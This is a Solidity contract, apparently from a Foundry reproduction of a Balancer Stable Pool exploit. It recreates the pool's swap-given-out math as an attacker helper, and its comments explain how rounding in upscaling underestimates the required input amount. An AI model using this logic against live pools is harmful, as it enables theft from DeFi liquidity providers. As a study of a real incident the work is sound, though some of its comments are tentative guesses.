// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

import { Test, console } from "forge-std/Test.sol";
import "@balancer-labs/v2-solidity-utils/contracts/math/FixedPoint.sol";
import "@balancer-labs/v2-solidity-utils/contracts/helpers/ScalingHelpers.sol";
import "@balancer-labs/pool-stable/contracts/StableMath.sol";


import "./BalancerAttack.sol";

contract BalancerAttackerTwo {
    using FixedPoint for uint256;

    /**
     * @dev This is a recreation of the core swap logic that gets called within the Balancer Stable Pool 
     * swap function. This is essentially _swapWithPool and _swapGivenOut, but without all the extra checks and
     * reads. Since we know the direction, type of swap (given out - kind = 1), and values such as amp and fee, 
     * this is the "effective" logic (and params) that gets called through the pool swap logic.
     * This even resolves to the exact signature of the 'helper' exploit contract function - 0x524c9e20.
     */
    function swapGivenOut(
        uint256[] memory balances,
        uint256[] memory scalingFactors,
        uint256 tokenIn,
        uint256 tokenOut,
        uint256 amountOut,
        uint256 amp,
        uint256 fee
    ) external returns (uint256[] memory) {
        
        _upscaleArray(balances, scalingFactors);

        uint256 amount = _upscale(amountOut, scalingFactors[tokenOut]); // alright well this is the core of the exploit as this actually rounds down the amount Out which in turns underestimates the required amountIn. For example, first round Exact calc results in 70,875.824329450750840712 but this function returns 70,875 when I suppose it should return 70876.

        uint256 invariant = StableMath._calculateInvariant(amp, balances); // and this as well I suppose. (I think) This is the reason for the specific trickAmount of like 17, as I think lower (small) numbers will have precision loss w/ newtons method - this might be a misunderstnading of the trickAmt tho we'll see

        uint256 amountIn = StableMath._calcInGivenOut( // This is the core math of the swap that eventually gets called after all the checks and reads and logic and whatever in the pool logic
            amp,
            balances,
            tokenIn,
            tokenOut,
            amount,
            invariant
        );        
        
        amountIn = _downscaleUp(amountIn, scalingFactors[tokenIn]);

        amountIn = _addSwapFeeAmount(amountIn, fee);

        _downscaleUpArray(balances, scalingFactors); // return it to the original balances (this is not in the actual Balancer _swapGivenOut function, but is needed for the exploit logic)

        balances[tokenIn] += amountIn;
        balances[tokenOut] -= amountOut;     

        return balances;
    }

    //Balancer helper function but instead of reading the pool's memory we just pass the fee directly
    function _addSwapFeeAmount(uint256 amount, uint256 fee) internal view returns (uint256) {
        // This returns amount + fee amount, so we round up (favoring a higher fee amount).
        return amount.divUp(fee.complement());
    }

}


